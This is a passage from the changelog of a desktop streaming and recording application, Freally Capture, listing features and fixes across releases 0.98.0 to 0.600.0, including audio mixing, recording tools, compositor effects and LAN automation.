  written next to the recording: uptime, average and peak bitrate per target, down-time percentage,
  the reconnect log, markers, alarms, and recording paths. Local only, shareable by you alone; off by
  default.
- **Encoder benchmark wizard (CAP-N52)** — a guided, fully-offline benchmark that actually *runs*
  short encode ladders (every detected encoder × preset × resolution × fps) on your machine, measures
  achieved fps and headroom, and recommends canvas/encoder/bitrate settings from the measurements —
  with one-click apply. Failures are listed, never hidden, so an encoder your machine offers but can't
  sustain is documented rather than silently dropped. Distinct from the first-run wizard, which only
  probes capabilities and applies heuristics; this measures. Refused while live or recording so it
  never steals the encoder mid-show.
- **Per-output source visibility (CAP-N53)** — flag any scene item as visible on the stream but not
  in the recording, or vice-versa, within a single canvas — keep alerts and chat on the live feed
  while the VOD recording stays clean. Hover **LIVE** / **REC** toggles on each source row; the master
  eye toggle still governs everything, and the operator's preview, projectors, and multiview always
  show the full program.
- **Looping text & advertising effects (Text FX)** — three new item filters aimed at unattended
  promo/ad loops: a **Perspective** filter that tilts any source (text, cameras, captures) away from
  the viewer as a flat plane with an optional far-edge fade — chain it after the existing endless
  **Scroll** filter for a full "Star Wars" opening-crawl — and a **Fade Loop** filter that fades an
  item in, holds, fades out, and holds hidden on a repeating cycle. All time-driven, so an ad runs
  itself.

## [0.600.0] — 2026-07-16 (Recording & Replay Depth — Phase 5)

> *Everything around the file.* Phase 5 builds out what happens to a recording before, during, and
> after it lands on disk: isolated per-source files, a clip trimmer, real transparency, event-driven
> splitting and chapter markers, an after-recording task pipeline, an integrity verifier, and SMPTE
> LTC timecode. Every new capability is off/neutral by default — an untouched recording is
> bit-identical to before — and nothing here adds a network call.

### Added

- **Per-source ISO recording (CAP-N40)** — record selected sources clean to their own files
  alongside the program, pre-composite (with or without the source's filters), at canvas size and
  frame rate so every ISO drops onto an editing timeline aligned with the program. Each remote guest
  is just a source, so per-guest ISOs come free. Own container/encoder per lane; audio is tapped
  post-filter but pre-fader/mute (a mix decision never silences an ISO file); the panic button holds
  the ISO lanes too. Off until sources are selected; honest lane-cost guidance up front.
- **Replay & clip trimmer (CAP-N41)** — a lightweight trim window for any saved wire recording:
  frame-step in/out points with live preview, and an honest export badge that says up front whether
  the clip will **stream-copy** (a keyframe-aligned in-point — near-instant, lossless) or re-encode.
  One click reframes to a 9:16 vertical master through the vertical-canvas geometry.
- **Alpha-channel recording (CAP-N42)** — record the program with real transparency to the owned
  `.frec` (a new header flag; the format version is unchanged, so alpha files stay playable
  everywhere and old files read back opaque). The recorder gets its own transparent-clear render, so
  the preview and stream keep the normal opaque program. Export to a **ProRes 4444** or **QuickTime
  Animation (QTRLE)** `.mov` master for NLEs through the labeled ffmpeg component.
- **Split on scene change / marker (CAP-N43)** — new event triggers for the owned `.frec` splitter:
  start a new part file on a scene switch, on a chapter-marker drop, or on a show-rundown step. Each
  part begins exactly on the event's frame boundary (one-second minimum part length so an event
  storm can't make confetti files). Wire containers split by time only, said plainly in Settings.
- **Auto-markers from events (CAP-N44)** — chapter markers dropped automatically by studio events —
  scene switches, replay saves, stream reconnects, dropped-frame bursts, alarm firings, and
  rule-engine actions — each with a typed label, alongside the existing manual marker hotkey. Labels
  ride into the mkv chapter titles and the `.chapters.txt` sidecar.
- **Post-record pipeline (CAP-N45)** — a per-profile after-recording task chain from a **closed,
  sandboxed** action set: verify → remux to MP4 → normalize loudness → apply a naming rule →
  move/copy to a folder → reveal in the file manager → notify Lua scripts. Runs in the background
  with a live queue view; the chain stops at the first failure. There is deliberately no
  "run a command" step.
- **Recording integrity verifier (CAP-N46)** — a fast local pass (post-finalize or on demand) that
  checks container structure, the finalization trailer, video frame continuity, per-track audio
  sample continuity, A/V interleave skew, and duration versus the recorder's wall-clock, producing a
  plain-language OK / warning / fail report. The owned `.frec` gets the deep treatment; wire files
  get an honest ffmpeg structure + decode-error scan.
- **LTC timecode source & reader (CAP-N47)** — an owned SMPTE 12M linear-timecode generator and
  reader (classic audio timecode, fully offline). Generate LTC onto an assignable mixer track (record
  it or route it to external gear); read incoming LTC from any audio input to drive a burn-in
  timecode line on the system-stats overlay and LTC-stamped chapter markers. Round-trip accurate to
  ±1 frame at 24/25/30 fps.

### Fixed

- **Chapter embedding no longer degrades when a vertical recording runs.** The mkv chapter-embed
  check now looks at the main recording's file alone, so a parallel vertical (or ISO) file no longer
  pushes a single-file mkv recording onto the sidecar path.

## [0.500.0] — 2026-07-15 (Audio Production Depth — Phase 4)

> *From mixer to console.* Phase 4 turns the shipped mixer into a broadcast console: physical
> output routing and aux/cue mixes, an N×M ducking matrix, a gain-sharing auto-mixer, EBU R128
> loudness normalization (live rider + post-record pass), a parametric EQ with a live spectrum, a
> de-esser and rumble guard, a soundboard, audio-only (podcast) recording, per-guest mix-minus with
> one-click voice-chain presets, and the discovery + MIT-clean foundation for CLAP **and VST3**
> plugin hosting. Everything is owned classic DSP — no ML, per the charter — and ships off/neutral
> by default, so an untouched mix is bit-identical to before.

### Added

- **Aux buses & physical output routing (CAP-N30)** — route the master mix or any of the six track
  buses to additional physical output devices, each with a trim, from a **Routing** matrix (the
  Audio Mixer's Routing button). A track bus sent to headphones is a cue mix that differs from the
  monitor. Defaults to today's exact behavior (only the monitor bus reaches a device).
- **Sidechain ducking matrix (CAP-N31)** — a consolidated **Ducking** grid of who ducks whom: any
  source can duck any set, each pair with its own depth, threshold, attack, and release. The engine
  stacks multiple duckers per strip, so one strip can be ducked by several triggers at once.
- **Gain-sharing auto-mixer (CAP-N32)** — a Dugan-style **Auto-mix** toggle per strip: across all
  auto-mixed mics the total gain is held ~constant and handed to whoever is speaking (a deterministic
  gain-sum-of-one law), ideal for multi-host panels and podcasts. Off by default.
- **EBU R128 loudness normalization (CAP-N34)** — a live **loudness rider** steers the program
  toward a target (−14 / −16 / −23 LUFS) with a peak ceiling, applied to the master and every track
  bus so recordings and streams land at a consistent level; plus a post-record **Normalize** action
  on the recordings list (ffmpeg `loudnorm`). Off by default.
- **Parametric EQ + spectrum view (CAP-N35)** — an N-band parametric EQ (bell / low-shelf /
  high-shelf / notch / high-pass / low-pass) with **draggable nodes over a live spectrum analyzer**;
  the curve is the same RBJ math the engine runs. Owned FFT; the analyzer arms per-strip only while
  the editor is open.
- **De-esser + rumble guard (CAP-N36)** — a split-band **de-esser** (a sibilance detector drives a
  dynamic high-shelf cut, phase-correct, no ML) and a clean 2nd-order low-cut **rumble guard** for
  desk thumps and plosives — both as regular audio filters.
- **Soundboard (CAP-N37)** — a pad grid of local audio clips with per-pad gain, choke groups
  (a new pad stops the last in its group), loop, hotkey, track assignment, and optional auto-duck
  of the rest of the mix while a pad plays. Pads decode through the labeled ffmpeg component into
  the mixer like any source.
- **Audio-only recording (CAP-N38)** — a **podcast mode** that records per-track **WAV** via the
  owned writer (no video encoder spun up at all), optionally transcoded to **FLAC/Opus** through the
  labeled ffmpeg component, with silent-skip markers written to a sidecar and CAP-M25 filename
  templates. From the recordings dialog.
- **Per-guest mix-minus & voice-chain presets (CAP-N39)** — one-click **voice-chain presets**
  (broadcast / podcast / clean gate→comp→EQ→limiter chains) applied to any strip, and an owned
  **mix-minus (N−1)** return per source (everyone in the program except that source) so a remote
  guest hears no echo.
- **Audio plugins — CLAP + VST3 discovery (CAP-N33)** — a **Plugins** panel that finds your
  installed **CLAP and VST3** plugins in the standard folders (opt-in, local-directory only, nothing
  fetched). Both formats are MIT-licensed, $0-clean; live hosting runs each plugin in a
  crash-isolated process with its own GUI — that host-process integration is in progress and the
  panel states the plan plainly rather than faking a toggle.
- **Live filter visualizers (plugin showpiece)** — every audio filter is now a visual instrument
  while its editor is open: a **transfer curve** for the dynamics (compressor / limiter / gate) with
  the live signal riding the curve, a **frequency-response curve** for the tone filters (EQ /
  de-esser / rumble guard), or a level readout for the rest — each beside **in / out / gain-reduction
  meters** that move with the audio, in the same sleek dark-analyzer look as the parametric EQ.
- **Desktop shortcut on Windows install** — the MSI now creates a **Freally Capture** desktop
  shortcut (removed on uninstall).

### Changed

- **VST3 is now MIT-licensed.** Steinberg relicensed the VST 3.8 SDK to MIT on **2025-10-29**, so
  the earlier "VST3 is GPLv3-or-proprietary, incompatible" note was corrected across `vst.rs`,
  `claphost.rs`, and `THIRD-PARTY-NOTICES.md` — VST3 is now a $0-clean plugin path on the same
  footing as CLAP.

## [0.400.0] — 2026-07-15 (Compositor & FX depth — Phase 3 complete)

> The second half of Phase 3 lands the five deferred motion-and-effects features, completing the
> phase: a **move (morph) transition**, **transition rules**, a **shader studio** for user WGSL
> effects, a **bezier mask** editor, and **track-matte stingers** with an optional program-audio
> duck. Plus a fix to two Help-menu links that did nothing.

### Added

- **Move (morph) transition (CAP-N20)** — a new transition kind: items that appear in *both* the
  outgoing and incoming scene (same source) animate from their old position/scale/rotation/crop to
  the new one instead of cutting; items in only one scene fade in or out. Eased with a
  smootherstep so the motion accelerates in and settles out.
- **Transition rules (CAP-N21)** — a per-scene-pair transition matrix (**Tools → Transition
  Rules**): scene A→B can use its own kind and duration instead of the default. Plus per-item
  **show/hide fade-in** (Edit Transform → Reveal): an item ramps in when it's made visible. All
  blend and move transitions are now eased.
- **Shader studio (CAP-N22)** — write a **user WGSL effect** as a filter: it's compiled and
  validated at runtime (an invalid shader is ignored — the source renders unfiltered, never a
  crash), with sliders auto-generated from `// @param` annotations, live editing, and a built-in
  gallery (grayscale, invert, scanlines, vignette).
- **Bezier mask (CAP-N28)** — a **freehand mask** filter: draw a closed path (drag the handles,
  double-click to add, right-click to remove), with preset shapes, per-edge feather, and invert.
  Export any path as a grayscale **luma-wipe** pattern for a shape-reveal transition.
- **Track-matte stingers (CAP-N29)** — a stinger can carry its transparency as a **track matte**
  (fill and matte packed **side-by-side** or **stacked**), so per-pixel alpha survives codecs that
  drop it (H.264/HEVC). Optionally **duck the program audio** under the stinger's own audio while
  it plays.

### Fixed

- **Help → Visit Website and Help Portal did nothing.** These menu links (and the same links in
  the About dialog) relied on the webview opening `target="_blank"`, which this Tauri build never
  does. They now open the OS browser through the app's vetted opener — **Visit Website** → the
  homepage, **Help Portal** → the documentation page.

## [0.310.0] — 2026-07-14 (Compositor & FX depth — Phase 3, part 1)

> The first half of Phase 3 (Compositor & FX Depth): motion-and-effects reach the canvas —
> new blur styles, a 3D tilt, a freeze-frame, one-click source clones, and broadcast-style
> **downstream keyers** that ride on top of every scene. Plus the three fixes reported against
> 0.301.0 — including a projector bug that could lock the whole desktop.

### Added

- **Blur family (CAP-N27)** — four new GPU filters beside the Gaussian blur: **directional**
  (motion streak along an angle), **radial** (spin about a center), **zoom** (dolly-zoom streak),
  and **pixelate** (mosaic). Each is a single planned pass with golden-frame tests.
- **3D / perspective transform (CAP-N23)** — an item can tilt in 3D: **Tilt X**, **Tilt Y**, and a
  **Perspective** strength in Edit Transform. A plain (untilted) transform renders pixel-identically
  — the projective matrix is used only when a tilt is applied.
- **Freeze-frame filter (CAP-N25)** — add a **Freeze** filter to a source and it holds its last
  frame; the program, preview, recording, and stream all freeze together. Toggle it to unfreeze.
- **Source clone (CAP-N26)** — a **Clone** button on every source row (⧉): one feed, many looks.
  The same source can sit in multiple scenes/spots, each item with its own transform and filter
  stack (the engine already keyed filters per item; this makes it one click).
- **Downstream keyers (CAP-N24)** — persistent overlay layers composited on the **program output**,
  above every scene, surviving scene cuts (a station logo, a LIVE badge, a lower-third). A new
  **Tools → Downstream Keyers** panel manages them: add any source, reorder, opacity, position/size,
  on/off per layer. They render into preview, recording, stream, and multiview alike.
- **What's New** now opens the running build's changelog **in-app** (the same read-only notes view
  the updater uses) instead of a browser tab — offline, always the notes that shipped.
- **Disk-space readout in the Stats dock** — a live **Disk** tile shows free space on the recording
  drive, and while recording a **Rec left** tile estimates the time until the drive is full at the
  current write rate (the same honest, `.frec`-aware estimate the low-disk warning uses). So you can
  see how much room is left as you record or stream.

### Fixed

- **Open Projector froze the whole desktop.** Opening a projector on a display asked the OS for
  exclusive fullscreen *during window creation* on the primary display, deadlocking the Windows
  event loop — the desktop locked up and the app had to be killed from Task Manager. Projectors are
  now a **borderless window sized to the chosen monitor** (what OBS's "fullscreen projector"
  actually is): no DWM mode switch, and Esc / Alt+F4 / the taskbar all keep working.
- **OBS scene import didn't pick the camera.** A Video Capture Device imported from OBS landed on
  "(current device)" with nothing selected — the importer dropped OBS's device entirely. It now
  carries OBS's friendly device name and resolves it to this machine's camera on import.

## [0.301.0] — 2026-07-14 (Menu bar & Settings modal)

> Desktop-app chrome, OBS-shaped but Freally's own: a real **menu bar** across the top and a
> **sidebar Settings modal** with OK / Cancel / Apply — so the Controls dock goes back to being
> live controls instead of a wall of launcher buttons.

### Added

- **Application menu bar** — File · Edit · View · Docks · Profile · Scene Collection · Tools · Help,
  across the top of the window. It is a pure dispatch layer over actions that already existed (the
  command palette's), so nothing new happens under the hood — the launchers just have a home now.
  File reaches Show Recordings / Remux / Settings / Show Settings Folder / Exit; Edit has
  undo-redo and copy/paste transform & filters; Tools gathers automation, rundown, hotkey map,
  A/V-sync, scripts, components, MIDI, PTZ, the remote API and the LAN panel; Profile and Scene
  Collection switch between saved sets; Help opens the docs, the changelog, a bug report, and the
  update check. Dropdowns are keyboard-navigable (arrow keys across and within menus) and
  screen-reader-labelled; items for features that don't exist yet are present but disabled.
- **OBS-style Settings modal** — a left sidebar of categories (**General · Appearance · Streaming ·
  Output · Replay · Hotkeys · Network · Accessibility · About**) with a grouped, scrollable pane and
  an **OK / Cancel / Apply** footer. **Nothing changes until you click Apply (or OK):** the modal
  edits a private copy, Apply is greyed out until you actually change something, and Cancel/Escape
  restores exactly what you had — theme and accent preview live while it's open but revert on cancel,
  leaving no trace. A per-category error surfaces inline with a dot on its sidebar entry.
- **Conflict-proof hotkey binding** — the Hotkeys category binds every action from a **dropdown of
  curated shortcuts**, not a text box. Picking a shortcut for one action removes it from every other
  action's menu, so two features can never hold the same key; **None** unbinds and returns it to the
  pool. A filter box narrows the list. Free-text entry is gone entirely, and the backend now rejects
  malformed accelerators structurally, so a nonsense binding can't be saved even by hand-editing.
- **Accessibility: mixer meter colours** — the new Accessibility category sets the VU-meter band
  colours, with a **colour-blind-safe preset** (Okabe-Ito) alongside Default and a Custom option.
- **Desktop shortcut folders** — File → Show Recordings / Show Settings Folder open the app's own
  folders in the file browser (an owned command, never a raw path from the webview).

### Changed

- **The Controls dock is now just controls.** All 18 dialog-launcher buttons (Settings, Output,
  Stream, Docks, Profiles, Scripts, Automation, Report-a-bug, Check-for-updates, …) moved into the
  menu bar; the dock keeps only what drives the broadcast — Start/Stop Recording, Go Live, Arm
  Replay, the panic button, Studio Mode, transitions. The crash-report and update-available prompts
  still surface on launch exactly as before.

## [0.300.1] — 2026-07-14 (The Phase 2 simplify pass)

> No new features: a four-angle cleanup review (reuse / simplification / efficiency / altitude)
> of the 0.300.0 changeset, applied. One visible fix rode along: the **input overlay's face
> compositor** still used the pre-fix alpha blend, so glyph edges drawn over transparency came
> out slightly dark — it now shares the corrected `compose::blit` with every other face source.

### Changed

- **Shared what 0.300.0 built and then bypassed.** The four hand-rolled alpha blits now call one
  compositor; the seek clamp, audio-sample decode, and child-process watchdog live once in
  `media.rs` (media, playlist, replay, and LAN ingest all adopt them); the four weak session
  registries are one `WeakRegistry`; the `{{variable}}` grammar is ONE function shared by titles
  and the automation engine (they can no longer drift); the LAN-ingest form, QR renderer,
  title-layer defaults, and option tables are single shared UI modules; the LAN IP probe, the
  Link sender's JPEG encoder, and the playlist's shuffle all call the helpers that already
  existed instead of carrying copies.
- **Real-time hygiene.** The mixer's visualizer tap no longer allocates per 10 ms block; the
  Freally Link sender writes frames header-then-payload instead of copying every JPEG program
  frame into an intermediate buffer; the split timer computes its comparison column once per
  session instead of per repaint; the LAN-ingest status check stopped re-stringing the source
  id on every drained frame.
- Assorted dead surface removed (an unread gamepad field, unused derives, over-public helpers)
  and ffmpeg argument prologues/probes deduplicated inside the decode module — byte-identical
  commands, stated once.

### Fixed

- **The Windows installer now creates a Desktop shortcut.** Tauri's NSIS template only makes a
  Start-Menu entry and offers no desktop-shortcut option, so no install ever put an icon on the
  Desktop — the installer hooks now create `Freally Capture.lnk` (the app's own icon) on every
  install and remove it on uninstall.
- **Alignment guides can now be cleared with one click.** Removing a guide meant dragging a
  1-pixel line off the canvas — precision work where a miss starts an item drag instead (whose
  magenta snap lines then read as "a new guide appeared", a live report). The guide toolbar
  gains a **Clear all guides** button, and the grab lane around each guide is wider.

## [0.300.0] — 2026-07-14 (New Sources & Overlays — CAP-N Phase 2)

> **Ten new things to put on the canvas — all local.** Instant replay rolls the buffer *into* the
> show, a gapless media playlist replaces the "one file at a time" media source, titles and
> scoreboards get a real layered designer with live control, and the canvas gains an audio
> visualizer, a performance HUD, a speedrun split timer, an input overlay, and cursor effects.
> Two LAN sources round it out: an SRT/RTMP listener so a phone or second PC can feed a scene, and
> **Freally Link**, an owned instance-to-instance share that needs no ffmpeg on either end.
>
> **The network invariant holds:** both LAN features are **off until you add them**, bind only the
> local machine, and never touch the internet. Nothing discovers, nothing dials out, and the app
> says so in every language. The input overlay and cursor effects read input **only while enabled**
> and never log or store a keystroke.

### Added

- **Instant-replay playback source** (CAP-N10). Roll the armed replay buffer straight into the
  program: a hotkey snapshots the last N seconds (stream copy — no re-encode) and plays them at
  100 / 50 / 25 %, **retimed, never frame-interpolated**. Scrub and pause while it plays; at the end
  the source clears back to transparent, so the show returns to live by itself. *Slow motion is
  silent by design — retimed audio would smear, and we don't fake it.*
- **LAN ingest source** (CAP-N11). A built-in **SRT/RTMP listener**: point any phone camera app,
  encoder, or second PC at the URL (shown with a QR code) and it lands in a scene with its own mixer
  strip. Off until added, binds the local machine only, never the internet. SRT carries an optional
  passphrase (AES); *RTMP has no authentication of its own — the form says so and prefers SRT.*
- **Freally Link** (CAP-N12). Two Freally instances on one LAN: enable the Link output on the
  sending machine and set its **pairing key** (the output cannot be enabled without one), hit
  **Scan the LAN** on the receiving one, type the key, and the program appears as a source —
  gaming PC to encoding PC, or an overflow-room monitor. A receiver that cannot present the key
  never sees a frame (constant-time compare, an honest "refused" error instead of a retry loop).
  An owned, hand-rolled wire protocol and mDNS discovery: **no ffmpeg needed on either end**, no
  broker, no server.
- **Input overlay source** (CAP-N13). Live keyboard, mouse, and gamepad visualization with four
  layouts (WASD, compact keyboard, dual-stick pad, 8-way fight stick) — pressed keys light up,
  clicks flash, sticks and triggers move. **Reads input only while the source is enabled, and never
  logs or stores anything.** Keyboard/mouse are Windows-first (said honestly in-product); gamepads
  work on all three OSes.
- **System-stats overlay source** (CAP-N14). The stats dock's *real measured numbers* — fps, CPU,
  memory, GPU compose time, dropped frames, and live bitrate — composited for your viewers, with
  per-line toggles. *GPU utilization is deliberately absent: we don't measure it, so we don't guess.*
- **Audio visualizer source** (CAP-N15). Classic FFT spectrum bars, an oscilloscope, or stereo VU
  meters, bound to any mixer strip, track bus, or the master mix. Tapped **post-fader** — a muted
  source visualizes flat, exactly as it sounds. Owned radix-2 FFT; no ML anywhere.
- **Title & scoreboard designer** (CAP-N16). Layered templates (text, image, shape) with outline and
  drop-shadow text, animate-in/out (fade, slide, wipe), fields bound to a watched file (CSV cell,
  JSON pointer) or a studio variable, and live control — swap a name, edit the score, fire the
  animation — without touching the scene.
- **Media playlist source** (CAP-N17). An ordered playlist that plays **truly gaplessly** (the whole
  trimmed list runs through one decode, so item boundaries are frame-exact), with per-item in/out
  trims and cue points, loop / shuffle / hold-last, next-previous hotkeys, and a "now playing"
  variable any Text source can show.
- **Speedrun split timer source** (CAP-N18). Import a LiveSplit `.lss` file and run it: comparisons
  against personal best, best segments, or average, gold-segment highlights, and global split / undo
  / skip / reset hotkeys. The file is read **only** — a run is never written back. *Process-memory
  auto-splitters are deliberately not supported (anti-cheat adjacency); splitting is by file and
  hotkey.*
- **Cursor highlight & click effects** (CAP-N19). A cursor halo, colour-coded left/right click
  ripples, and optional keystroke ghosting drawn onto display and window captures — tutorial-maker
  table stakes, on the owned cursor path. Windows-only, honestly (macOS and Linux composite their own
  cursor); keystrokes are drawn, never logged.

### Fixed

- **Sharp-bilinear scaling was blurrier than plain bilinear** (regression in 0.200.0's CAP-N70).
  The shader measured texel *edges* rather than centres, so most of every texel landed on the 50/50
  border blend. It now holds each texel's centre and crosses to its neighbour inside a narrow seam,
  which is what the mode is for. The new per-scaler golden-frame tests (owed since 0.200.0) pin it.

### Packaging note

- **The Windows MSI carries ProductVersion `0.230.0` internally.** Windows Installer caps the MSI
  minor version at 255, which the 0.300.0 rung exceeds — the first release where the "+100 per
  phase" scheme meets that limit. The mapping is `MSI minor = 200 + app-minor ÷ 10`
  (0.400.0 → `0.240.0` … 0.900.0 → `0.290.0`, then 1.0.0 → `1.0.0`), strictly increasing so MSI
  upgrades keep replacing older installs. Only the MSI's internal version differs: the app, the
  NSIS installer, the updater, and About all say **0.300.0**.

## [0.200.0] — 2026-07-13 (Automation + Capture & Device Depth — CAP-N Phases 1 & 9)

> Two themed phases in one release, so the version crosses two rungs (0.99.0 → 0.200.0). **Phase 1
> — Automation** makes the studio drive itself: a rules engine, macros with variables, MIDI and OSC
> control surfaces, hotkey chords and layers, a LAN touch panel, a tally-light service, PTZ camera
> control, and a timed show rundown. **Phase 9 — Capture & Device Depth** finishes the glass-to-canvas
> path: a low-latency passthrough monitor, pixel-perfect scaling, punch-in zoom, auto black-bar crop,
> window↔app-audio auto-linking, and HDR→SDR tone-mapping. Ships alongside the **scene backdrop** and
> **true reverse media playback** built earlier in the cycle.
>
> **The whole automation surface shares one design invariant:** every rule, macro, MIDI pad, OSC
> address, panel button, and rundown step dispatches through a single fixed command allowlist — the
> same one the WebSocket remote API exposes. No control surface can name a file, spawn a process, or
> reach the internet **by construction**, and every network surface is off by default and binds
> loopback unless LAN is explicitly enabled.

### Added

- **Scene backdrop / wallpaper.** Pin any image, looping GIF, or looping video behind the capture as
  a full-canvas or half-screen (left / right / top / bottom) backdrop, with the capture auto-seated
  in the other half. Mouse-wheel zoom on the capture or the backdrop, a real-time Flip filter, a
  "hold until recording starts" mode with a pre-record preview, and a hide/show toggle so a tutorial
  video can play full-frame before the capture returns.
- **True reverse media playback + full transport.** A real reverse render (bounded-memory, segmented,
  cached) plus scrub, seek-from-anywhere, play/pause, and a loop toggle — a backdrop video behaves
  like a regular player, on the operator's cue.
- **Automation rules engine** (CAP-N01). Nine edge-triggered triggers — scene switch, stream state,
  recording state, source error, audio level crossing, system idle, window focus, time of day, and a
  watched file changing — gated by conditions (a variable equals, streaming, recording) that run
  studio actions. Every rule ships **disabled**; the engine is a no-op until one is turned on.
- **Macros, variables & sequences** (CAP-N02). Named step sequences (run an action, wait, set a
  variable) with a repeat count and an optional global hotkey, runnable from the UI, a hotkey, a rule,
  or the remote API. Studio **variables** interpolate `{{name}}` into any Text source and update it
  live the moment a macro sets the value.
- **MIDI control surfaces** (CAP-N03). MIDI-learn a pad, knob, or fader onto a studio action, macro,
  scene switch, mixer fader, or mute, with **LED and motor-fader feedback** that mirrors the studio's
  real state (the REC pad lights because you are recording). No MIDI port opens until one is chosen.
- **OSC control** (CAP-N04). TouchOSC-class controllers and lighting desks drive the studio over Open
  Sound Control — `/scene/switch`, `/record/start`, `/macro/run`, `/mixer/vol`, and more. Off by
  default, loopback unless LAN. *OSC has no authentication of its own — the LAN toggle says so.*
- **Hotkey chords & layers** (CAP-N05). Two-stroke chords (`Ctrl+K, 3`) where the bare second key is
  only claimed while the chord is pending, plus sticky layers so a small keyboard drives many actions.
- **LAN touch panel** (CAP-N06). The app serves a control page — scene buttons with live tally, mixer
  faders, and action keys — to any phone on the network, reached by a QR code. Off by default, a
  password on every request, loopback unless LAN, and the page is embedded (nothing is fetched from
  the internet).
- **Tally light service** (CAP-N07). A full-screen red/green tally page any spare phone can display;
  `?scene=NAME` watches one scene, otherwise it tracks the program's live state.
- **PTZ camera control** (CAP-N08). Pan / tilt / zoom cameras over VISCA-over-IP with named presets
  and per-scene auto-recall (a scene going on program recalls its bound shot). LAN-only; a camera
  exists only because its address was entered — nothing is discovered.
- **Show rundown** (CAP-N09). An ordered playlist of steps — a scene and how long it holds, plus
  optional actions — with manual or automatic advance and a live "next up + remaining time". Running
  a rundown switches scenes the ordinary, undoable way; it never edits the scene collection.
- **Low-latency passthrough monitor** (CAP-N69). A projector that shows a capture device's **raw**
  frames — no scenes, no filters, no compositor — with a measured capture→display latency readout, so
  a capture-card game feed can be watched with minimal delay.
- **Pixel-perfect scaling modes** (CAP-N70). Per-item smooth, nearest-neighbor, integer-snapped, or
  sharp-bilinear scaling — retro/pixel-art content reaches the canvas without blur.
- **Punch-in zoom & follow pan** (CAP-N71). Wheel-zoom into any capture with a critically-damped
  animation, three hotkey presets, and an optional follow mode that tracks the cursor.
- **Auto black-bar crop** (CAP-N72). Detect and crop letterbox/pillarbox bars from a source, one-shot
  or continuously as the content's aspect changes.
- **Window↔app-audio auto-link** (CAP-N73). Capture a window's application audio alongside it; hiding
  the window mutes the linked strip and showing it unmutes — without ever clobbering a manual mute.
- **HDR→SDR tone-map for capture** (CAP-N74). Map an HDR display's output to the SDR canvas
  (clip / hue-preserving maxRGB / Reinhard / BT.2408 knee) with an adjustable paper-white level, tuned
  live per display without restarting the capture.

### Security & reliability

- Every automation surface routes through the shared remote-API allowlist (`ALLOWED_COMMANDS`), so no
  rule, macro, MIDI/OSC binding, panel button, or rundown step can reach a command the app's own
  buttons don't — verified by a test that the allowlist and its dispatch arms cannot drift apart.
- The `FileChanged` trigger honors the existing remote-path guard, so watching a file never probes a
  UNC path (no NTLM credential leak).
- Both LAN control surfaces (panel, OSC) warn in Settings that LAN traffic is unencrypted before the
  port opens to the network.

## [0.99.0] — 2026-07-12 (Sources, devices & calibration — CAP-M Batch 3)

> The third and final must-have batch: everything between the glass and the canvas. Built-in
> test signals and a guided A/V sync workbench to calibrate the whole chain; timer/clock and
> file-bound text sources for shows that run on data; a hotkey map that audits every binding;
> the missing mixer console features; and real device depth — deinterlacing and cross-platform
> camera controls with per-device profiles.

### Added
- **Test signal sources** (CAP-M21). SMPTE-style color bars, a calibration grid/crosshatch, a
  motion sweep, the 1 kHz lineup tone (−20 dBFS), and a combined **A/V sync flash+beep**
  pattern generated from one clock — verify scenes, encoders, projectors, and stream targets
  with no camera plugged in.
- **An A/V sync calibration workbench** (CAP-M20). A guided tool that plays the flash+beep
  pattern through your display and speakers, watches your camera and microphone capture it
  back, measures the offset by pure signal processing (onset detection over several cycles,
  with honest failure guidance — dark room, silent mic, room noise that isn't the pattern),
  and offers to apply the result to the microphone's sync offset. The manual slider stays as
  the fallback. Loopback honesty: your display/speaker latency is part of what's measured.
- **Timer & clock sources** (CAP-M15). A text-source family: wall clock (strftime formats +
  fixed UTC offset), countdown (to a duration or the next wall time, with an at-zero action —
  flash the face or switch scene), count-up stopwatch, and time since live / since recording.
  Start/pause/reset from the source's properties or two new global hotkeys (all timers at
  once). Faces repaint only when their text changes.
- **Text from file + data binding** (CAP-M16). A Text source can bind to a watched local
  file: the whole `.txt`, one CSV cell (header name or index), or one JSON value (RFC 6901
  pointer) — re-read within half a second of a change, tolerating atomic-write (temp+rename)
  editors by keeping the last good value on screen. The scoreboard/lower-third foundation,
  no service required. The OBS importer now maps "read from file" too.
- **A hotkey map** (CAP-M14). One searchable, filterable table of **every** binding — global
  actions and per-source push-to-talk/push-to-mute — with honest conflict signals: the same
  chord written two ways is flagged as shared, and a key the OS refused to register (owned by
  another app, or unavailable on this compositor) says so. Exports a Markdown cheat sheet to
  Downloads. Settings → Hotkeys binds; this audits and documents.
- **Mixer completeness: pan, solo, mono** (CAP-M19). Per-strip stereo **balance** (center is
  bit-identical to no pan), **PFL solo** (the monitor hears only soloed strips — the program
  mix never changes), and per-source **mono downmix**.
- **Deinterlacing for device sources** (CAP-M17). Per-device discard / bob / linear / blend /
  motion-adaptive (yadif-class) with field-order selection — pure CPU on the capture thread,
  identical on every OS. Changing the mode restarts the device, like a format change.
- **Camera controls with per-device profiles** (CAP-M18). Exposure, white balance, focus,
  zoom, gain (and more) for webcams and capture cards through one cross-platform path — UVC
  via the native APIs on Windows/Linux; macOS surfaces whatever AVFoundation reports, which
  is often nothing, and the panel says so honestly. Every adjustment saves into a per-device
  profile that reapplies on hotplug and restart.

## [0.98.0] — 2026-07-12 (Broadcast safety & reliability — CAP-M Batch 2)

> The second must-have batch: *don't lose the show*. The studio now catches failures before you go
> live (a pre-flight checklist), while you're live (always-on safety alarms, a mid-session encoder
> failover, a source health dashboard), and after the worst happens (crash-safe recordings with a
> next-launch repair, a quit guard that finalizes everything in order). And when you need to hide
> everything *right now*, there's a panic button.

### Added
- **Recording filename templates** (CAP-M25). Token-based naming — `{prefix}`, `{date}`, `{time}`,
  `{scene}`, `{profile}`, `{canvas}`, `{marker-count}`, and a persisted `{counter}` — for recordings,
  replay saves and stills, with collision-safe auto-suffixing and **per-output folders** for replays
  and stills. Names are sanitized against every platform's reserved characters; a template typo is
  caught at save time.
- **A source health dashboard** (CAP-M13). One palette-opened panel with every source's live state,
  fps, **last-frame age**, dropped-frame count and restart history — plus per-source Restart and
  Properties. Sources the engine isn't running honestly read "inactive".
- **A quit guard + orderly shutdown** (CAP-M23). Closing the studio while live, recording, or
  replay-armed asks first — listing exactly what will happen — then ends the stream, finalizes the
  recording, and flushes the replay buffer **in order** before exiting. A crash-marker file now
  distinguishes clean exits from crashes.
- **Crash-safe recordings + a salvage prompt** (CAP-M11). mp4/mov recordings are written
  **fragmented** (an index flush per keyframe), so a crash or power cut leaves a playable file
  instead of an unreadable one. If a session dies uncleanly mid-recording, the next launch offers a
  one-click **repair** into a `(repaired)` copy — the original is never touched.
- **Mid-session encoder failover** (CAP-M12). If the hardware encoder faults mid-stream or
